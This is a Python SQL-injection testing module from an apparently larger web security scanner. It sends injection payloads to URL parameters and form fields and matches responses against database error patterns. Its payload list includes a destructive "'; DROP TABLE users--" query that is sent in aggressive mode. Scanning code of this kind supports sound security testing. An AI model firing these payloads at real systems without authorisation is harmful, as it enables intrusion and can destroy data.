"""
SQL Injection Testing Module
Tests for SQL injection vulnerabilities using various techniques
"""

import logging
import time
from typing import List
from security_scanner import ScanResult

logger = logging.getLogger(__name__)


# SQL Injection Payloads
SQL_PAYLOADS = [
    # Error-based
    "'",
    '"',
    "' OR '1'='1",
    "' OR '1'='1' --",
    "' OR '1'='1' /*",
    "admin' --",
    "admin' #",
    "admin'/*",
    "' or 1=1--",
    "' or 1=1#",
    "' or 1=1/*",
    "') or '1'='1--",
    "') or ('1'='1--",
    # Union-based
    "' UNION SELECT NULL--",
    "' UNION SELECT NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL--",
    # Boolean-based blind
    "' AND '1'='1",
    "' AND '1'='2",
    # Time-based blind
    "' AND SLEEP(5)--",
    "'; WAITFOR DELAY '00:00:05'--",
    "' AND pg_sleep(5)--",
    # Stacked queries
    "'; DROP TABLE users--",
    "'; SELECT * FROM users--",
]

# SQL error patterns that indicate vulnerability
SQL_ERROR_PATTERNS = [
    "sql syntax",
    "mysql_fetch",
    "mysqli",
    "odbc_exec",
    "sqlite_query",
    "pg_query",
    "ora-01756",
    "syntax error",
    "unclosed quotation",
    "quoted string not properly terminated",
    "microsoft sql native client",
    "sqlstate",
    "warning: mysql",
    "valid mysql result",
    "postgresql query failed",
    "unterminated string literal",
]


def test_sql_injection(
    target_url: str, session, forms: List, crawled_urls: List[str], intensity: str
) -> List[ScanResult]:
    """
    Test for SQL injection vulnerabilities

    Args:
        target_url: Base target URL
        session: Requests session object
        forms: List of discovered forms
        crawled_urls: List of crawled URLs
        intensity: Scan intensity level

    Returns:
        List of findings
    """
    findings = []

    logger.info("Testing for SQL injection vulnerabilities")

    # Test GET parameters
    findings.extend(_test_get_parameters(session, crawled_urls, intensity))

    # Test forms
    if intensity in ["active", "aggressive"]:
        findings.extend(_test_forms(session, forms, intensity))

    return findings


def _test_get_parameters(session, urls: List[str], intensity: str) -> List[ScanResult]:
    """Test SQL injection in GET parameters"""
    findings = []
    tested_params = set()

    for url in urls:
        if "?" not in url:
            continue

        from urllib.parse import urlparse, parse_qs, urlencode

        parsed = urlparse(url)
        params = parse_qs(parsed.query)

        for param_name in params.keys():
            # Avoid testing same parameter multiple times
            param_key = f"{parsed.netloc}{parsed.path}:{param_name}"
            if param_key in tested_params:
                continue
            tested_params.add(param_key)

            # Test with payloads - Scale properly by intensity
            if intensity == "passive":
                payloads_to_test = SQL_PAYLOADS[:3]  # Low: minimal testing
            elif intensity == "active":
                payloads_to_test = SQL_PAYLOADS[:10]  # Medium: moderate testing
            else:  # aggressive
                payloads_to_test = SQL_PAYLOADS  # High: comprehensive testing

            for payload in payloads_to_test:
                test_params = params.copy()

                test_params[param_name] = [payload]

                query_string = urlencode(test_params, doseq=True)
                test_url = (
                    f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{query_string}"
                )

                try:
                    # Step 1: Test with first payload
                    response1 = session.get(test_url, timeout=10, verify=False)
                    response_text1 = response1.text.lower()

                    # Check for SQL errors in Step 1
                    error_found_step1 = False
                    matched_pattern = None
                    for error_pattern in SQL_ERROR_PATTERNS:
                        if error_pattern in response_text1:
                            error_found_step1 = True
                            matched_pattern = error_pattern
                            break

                    # Step 2: Confirm with alternate payload (2-step verification)
                    if error_found_step1:
                        # Use alternate payload for confirmation
                        confirm_payload = (
                            "' AND '1'='2"
                            if payload != "' AND '1'='2"
                            else "' OR '1'='1"
                        )
                        confirm_params = params.copy()
                        confirm_params[param_name] = [confirm_payload]
                        confirm_query = urlencode(confirm_params, doseq=True)
                        confirm_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{confirm_query}"

                        response2 = session.get(confirm_url, timeout=10, verify=False)
                        response_text2 = response2.text.lower()

                        # Only report if Step 2 also shows SQL behavior
                        if any(
                            pattern in response_text2 for pattern in SQL_ERROR_PATTERNS
                        ):
                            # Sanitize evidence
                            from security_scanner import sanitize_evidence

                            sanitized_body1, _ = sanitize_evidence(response1.text)

                            findings.append(
                                ScanResult(
                                    vuln_type="SQL Injection",
                                    severity="VULNERABILITY",  # Proof-based classification
                                    title=f'SQL Injection in parameter "{param_name}"',
                                    description=(
                                        f'The parameter "{param_name}" is vulnerable to SQL injection. '
                                        f"Confirmed with 2-step verification: both payloads triggered SQL errors."
                                    ),
                                    affected_url=url,
                                    metasploit_modules=[
                                        "exploit/multi/http/sql_injection",
                                        "auxiliary/scanner/http/sqli",
                                    ],
                                    proof_of_concept=(
                                        f"STEP 1:\nGET {test_url}\nPayload: {payload}\n"
                                        f"Error: {matched_pattern}\n\n"
                                        f"STEP 2 (Confirmation):\nGET {confirm_url}\n"
                                        f"Payload: {confirm_payload}\nError confirmed\n\n"
                                        f"Response snippet: {sanitized_body1}"
                                    ),
                                    cvss_score=9.8,
                                    cwe_id="CWE-89",
                                    confidence="HIGH",  # 2-step confirmation
                                    requires_manual_review=False,
                                )
                            )
                            logger.warning(
                                f"SQL injection confirmed in {url} (param: {param_name})"
                            )
                            break

                    # Time-based blind SQL injection (with baseline comparison)
                    if (
                        "SLEEP" in payload
                        or "WAITFOR" in payload
                        or "pg_sleep" in payload
                    ):
                        # Step 1: Get baseline timing
                        baseline_start = time.time()
                        try:
                            baseline_response = session.get(
                                url, timeout=5, verify=False
                            )
                            baseline_time = time.time() - baseline_start
                        except:
                            baseline_time = 0.5  # Default baseline

                        # Step 2: Test with sleep payload
                        start_time = time.time()
                        try:
                            response = session.get(test_url, timeout=12, verify=False)
                            elapsed = time.time() - start_time

                            # Delta comparison (ChatGPT requirement)
                            delta = elapsed - baseline_time
                            if delta >= 4.0:  # Significant delay (5s - 1s tolerance)
                                findings.append(
                                    ScanResult(
                                        vuln_type="SQL Injection (Time-Based Blind)",
                                        severity="VULNERABILITY",  # Proof-based
                                        title=f'Time-Based Blind SQL Injection in "{param_name}"',
                                        description=(
                                            f'The parameter "{param_name}" is vulnerable to '
                                            f"time-based blind SQL injection. Confirmed with delta "
                                            f"comparison: baseline {round(baseline_time, 2)}s, "
                                            f"sleep payload {round(elapsed, 2)}s."
                                        ),
                                        affected_url=url,
                                        proof_of_concept=(
                                            f"BASELINE:\nGET {url}\nTime: {round(baseline_time, 2)}s\n\n"
                                            f"SLEEP PAYLOAD:\nGET {test_url}\nPayload: {payload}\n"
                                            f"Time: {round(elapsed, 2)}s\nDelta: {round(delta, 2)}s"
                                        ),
                                        remediation=(
                                            "Use parameterized queries. "
                                            "Implement proper input validation."
                                        ),
                                        cvss_score=8.5,
                                        cwe_id="CWE-89",
                                        confidence="HIGH",  # Delta-based confirmation
                                        requires_manual_review=False,
                                        metasploit_modules=[
                                            "auxiliary/scanner/http/blind_sql_query"
                                        ],
                                    )
                                )
                                logger.warning(
                                    f"Time-based blind SQLi confirmed in {url} "
                                    f"(param: {param_name}, delta: {round(delta, 2)}s)"
                                )
                        except BaseException:
                            pass

                except Exception as e:
                    logger.debug(f"Error testing {url}: {e}")
                    continue

    return findings


def _test_forms(session, forms: List, intensity: str) -> List[ScanResult]:
    """Test SQL injection in form inputs"""
    findings = []

    for form in forms:
        form_url = form["url"]
        method = form["method"]
        inputs = form["inputs"]

        for input_field in inputs:
            input_name = input_field["name"]

            # Skip certain input types
            if input_field["type"] in ["hidden", "submit", "button", "file"]:
                continue

            # Test with payloads - Scale properly by intensity
            if intensity == "passive":
                payloads_to_test = SQL_PAYLOADS[:2]  # Low: minimal testing
            elif intensity == "active":
                payloads_to_test = SQL_PAYLOADS[:8]  # Medium: moderate testing
            else:  # aggressive
                payloads_to_test = SQL_PAYLOADS  # High: comprehensive testing

            for payload in payloads_to_test:
                # Build form data
                form_data = {}
                for inp in inputs:
                    if inp["name"] == input_name:
                        form_data[inp["name"]] = payload
                    else:
                        # Use safe default values
                        if inp["type"] == "email":
                            form_data[inp["name"]] = "test@example.com"
                        elif inp["type"] == "password":
                            form_data[inp["name"]] = "testpassword"
                        else:
                            form_data[inp["name"]] = "test"

                try:
                    if method == "post":
                        response = session.post(
                            form_url, data=form_data, timeout=10, verify=False
                        )
                    else:
                        response = session.get(
                            form_url, params=form_data, timeout=10, verify=False
                        )

                    response_text = response.text.lower()

                    # Check for SQL errors
                    for error_pattern in SQL_ERROR_PATTERNS:
                        if error_pattern in response_text:
                            # Sanitize evidence
                            from security_scanner import sanitize_evidence

                            sanitized_body, _ = sanitize_evidence(response.text)
                            sanitized_data = str(
                                {
                                    k: "[REDACTED]" if k != input_name else v
                                    for k, v in form_data.items()
                                }
                            )

                            findings.append(
                                ScanResult(
                                    vuln_type="SQL Injection",
                                    severity="VULNERABILITY",  # Proof-based
                                    title=f'SQL Injection in form field "{input_name}"',
                                    description=(
                                        f'Form field "{input_name}" is vulnerable to SQL injection. '
                                        f"Payload triggered database error: {error_pattern}"
                                    ),
                                    affected_url=form_url,
                                    metasploit_modules=[
                                        "exploit/multi/http/sql_injection",
                                        "auxiliary/scanner/http/sqli",
                                    ],
                                    proof_of_concept=(
                                        f"{method.upper()} {form_url}\n"
                                        f"Data: {sanitized_data}\n"
                                        f"Payload in '{input_name}': {payload}\n"
                                        f"Error: {error_pattern}\n\n"
                                        f"Response snippet: {sanitized_body}"
                                    ),
                                    cvss_score=9.8,
                                    cwe_id="CWE-89",
                                    confidence="HIGH",  # Error-based proof
                                    requires_manual_review=False,
                                )
                            )
                            logger.warning(
                                f"SQL injection in form {form_url} (field: {input_name})"
                            )
                            break

                except Exception as e:
                    logger.debug(f"Error testing form {form_url}: {e}")
                    continue

    return findings
